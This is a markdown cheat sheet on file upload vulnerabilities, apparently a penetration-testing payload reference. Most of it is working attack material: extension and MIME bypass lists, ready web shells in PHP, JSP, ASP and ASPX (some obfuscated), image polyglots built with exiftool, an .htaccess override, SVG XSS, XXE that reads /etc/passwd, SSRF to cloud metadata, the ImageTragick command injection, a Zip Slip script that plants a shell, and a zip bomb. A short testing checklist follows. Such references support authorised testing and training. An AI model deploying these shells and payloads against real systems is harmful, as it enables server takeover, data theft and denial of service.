# File Upload Vulnerabilities

## Overview

File upload vulnerabilities occur when a web application allows uploading files without properly validating file type, content, size, or storage location. This can lead to remote code execution, XSS, or denial of service.

## Extension Bypass

### PHP

```
.php
.php3
.php4
.php5
.php7
.phtml
.pht
.phps
.phar
.pgif
.inc
```

### ASP / ASPX

```
.asp
.aspx
.ashx
.asmx
.ascx
.config
.cshtml
.vbhtml
```

### JSP

```
.jsp
.jspx
.jsw
.jsv
.jspf
.war
```

### Other Server-Side

```
.cgi
.pl
.py
.rb
.sh
.shtml
.shtm
```

### Double Extensions

```
file.php.jpg
file.php.png
file.jpg.php
file.php.xxx        # Unknown extension may be processed as PHP
file.php%00.jpg      # Null byte (legacy PHP < 5.3.4)
file.php\x00.jpg     # Null byte variant
```

### Case Manipulation

```
file.pHp
file.PhP
file.PHP
file.Php5
```

### Trailing Characters

```
file.php.
file.php..
file.php...
file.php%20
file.php%0a
file.php%0d%0a
file.php/
file.php.\
```

### Alternative Separators (IIS / Windows)

```
file.asp;.jpg        # IIS semicolon bypass
file.asp::$DATA      # NTFS alternate data stream
file.asp::$DATA.jpg
```

## MIME Type / Content-Type Bypass

Applications may check the `Content-Type` header. Set it to an allowed type:

```
Content-Type: image/jpeg
Content-Type: image/png
Content-Type: image/gif
Content-Type: application/pdf
Content-Type: application/octet-stream
```

Example request:
```http
POST /upload HTTP/1.1
Content-Type: multipart/form-data; boundary=----Boundary

------Boundary
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/jpeg

<?php system($_GET['cmd']); ?>
------Boundary--
```

## Magic Bytes / File Signature Bypass

Prepend valid file signatures to the malicious file:

### GIF

```
GIF89a;
<?php system($_GET['cmd']); ?>
```

### JPEG

```python
# Python - prepend JPEG magic bytes
payload = b'\xFF\xD8\xFF\xE0' + b'<?php system($_GET["cmd"]); ?>'
```

### PNG

```python
# PNG magic bytes
payload = b'\x89PNG\r\n\x1a\n' + b'<?php system($_GET["cmd"]); ?>'
```

### PDF

```
%PDF-1.5
<?php system($_GET['cmd']); ?>
```

## Web Shell Payloads

### PHP

```php
<?php system($_GET['cmd']); ?>
<?php echo shell_exec($_GET['cmd']); ?>
<?php passthru($_GET['cmd']); ?>
<?= `$_GET[cmd]` ?>
<?php eval($_POST['cmd']); ?>

<!-- Obfuscated -->
<?php $x='sys'.'tem'; $x($_GET['cmd']); ?>
<?php $_GET[0]($_GET[1]); ?>
<?php preg_replace('/.*/e', 'system("id")', ''); ?>  <!-- PHP < 7 -->
```

### JSP

```jsp
<%@ page import="java.util.*,java.io.*"%>
<%
String cmd = request.getParameter("cmd");
Process p = Runtime.getRuntime().exec(cmd);
BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
String line;
while ((line = br.readLine()) != null) out.println(line);
%>
```

### ASP Classic

```asp
<%
Set objShell = Server.CreateObject("WScript.Shell")
Set objExec = objShell.Exec("cmd /c " & Request("cmd"))
Response.Write(objExec.StdOut.ReadAll())
%>
```

### ASPX

```aspx
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%
string cmd = Request["cmd"];
Process p = new Process();
p.StartInfo.FileName = "cmd.exe";
p.StartInfo.Arguments = "/c " + cmd;
p.StartInfo.RedirectStandardOutput = true;
p.StartInfo.UseShellExecute = false;
p.Start();
Response.Write(p.StandardOutput.ReadToEnd());
%>
```

## Polyglot Files

Files that are valid in multiple formats simultaneously.

### PHP-JPEG Polyglot

Use `exiftool` to embed PHP in image metadata:

```bash
# Embed PHP in JPEG comment
exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg
mv image.jpg image.php.jpg

# Or in EXIF data
exiftool -DocumentName='<?php system($_GET["cmd"]); ?>' image.jpg
```

### PHP-GIF Polyglot

```
GIF89a;<?php system($_GET['cmd']); ?>
```

Save as `shell.gif.php` or `shell.php` with GIF magic bytes.

## .htaccess Upload

If you can upload `.htaccess` to control Apache behavior:

```apache
# Make .txt files execute as PHP
AddType application/x-httpd-php .txt

# Or use any custom extension
AddType application/x-httpd-php .evil
```

Then upload `shell.evil` or `shell.txt` with PHP code.

## SVG-Based Attacks

### XSS via SVG

```xml
<?xml version="1.0" standalone="no"?>
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.cookie)">
  <circle r="50"/>
</svg>
```

### XXE via SVG

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<svg xmlns="http://www.w3.org/2000/svg">
  <text x="0" y="20">&xxe;</text>
</svg>
```

### SSRF via SVG

```xml
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
  <image xlink:href="http://169.254.169.254/latest/meta-data/" width="100" height="100"/>
</svg>
```

## Image Tragick (ImageMagick CVE-2016-3714)

```
push graphic-context
viewbox 0 0 640 480
fill 'url(https://example.com/image.jpg"|id > /tmp/pwned")'
pop graphic-context
```

Save as `exploit.mvg` or `exploit.svg`.

## ZIP-Based Attacks

### Zip Slip (Path Traversal in ZIP)

Create a ZIP with entries like `../../../etc/cron.d/evil`:

```python
import zipfile
z = zipfile.ZipFile('evil.zip', 'w')
z.writestr('../../../var/www/html/shell.php', '<?php system($_GET["cmd"]); ?>')
z.close()
```

### ZIP Bomb

```bash
# Small ZIP that expands to massive size
dd if=/dev/zero bs=1M count=1024 | zip bomb.zip -
```

## Upload Location Discovery

```
# Common upload directories
/uploads/
/upload/
/files/
/images/
/media/
/attachments/
/static/uploads/
/wp-content/uploads/
/tmp/
```

## Content-Disposition Filename Tricks

```http
# Path traversal in filename
Content-Disposition: form-data; name="file"; filename="../../../var/www/html/shell.php"

# Multiple filenames (parser confusion)
Content-Disposition: form-data; name="file"; filename="safe.jpg"; filename="shell.php"

# Null byte in filename
Content-Disposition: form-data; name="file"; filename="shell.php%00.jpg"

# Unicode normalization
Content-Disposition: form-data; name="file"; filename="shell.ⓟⓗⓟ"
```

## Detection Methodology

1. Upload a normal allowed file, note the response and storage location
2. Try uploading a file with a blocked extension to see error handling
3. Test double extensions, case manipulation, trailing characters
4. Change Content-Type header to an allowed MIME type
5. Add magic bytes to the beginning of the payload
6. Try uploading .htaccess or web.config
7. Try SVG with embedded XSS/XXE
8. Test path traversal in the filename
9. If ZIP upload is supported, test Zip Slip

## Tools

- **Burp Suite**: Modify upload requests, Intruder for extension fuzzing
- **exiftool**: Embed payloads in image metadata
- **fuxploider**: Automated file upload vulnerability scanner
- **upload-scanner** (Burp extension): Automated upload testing
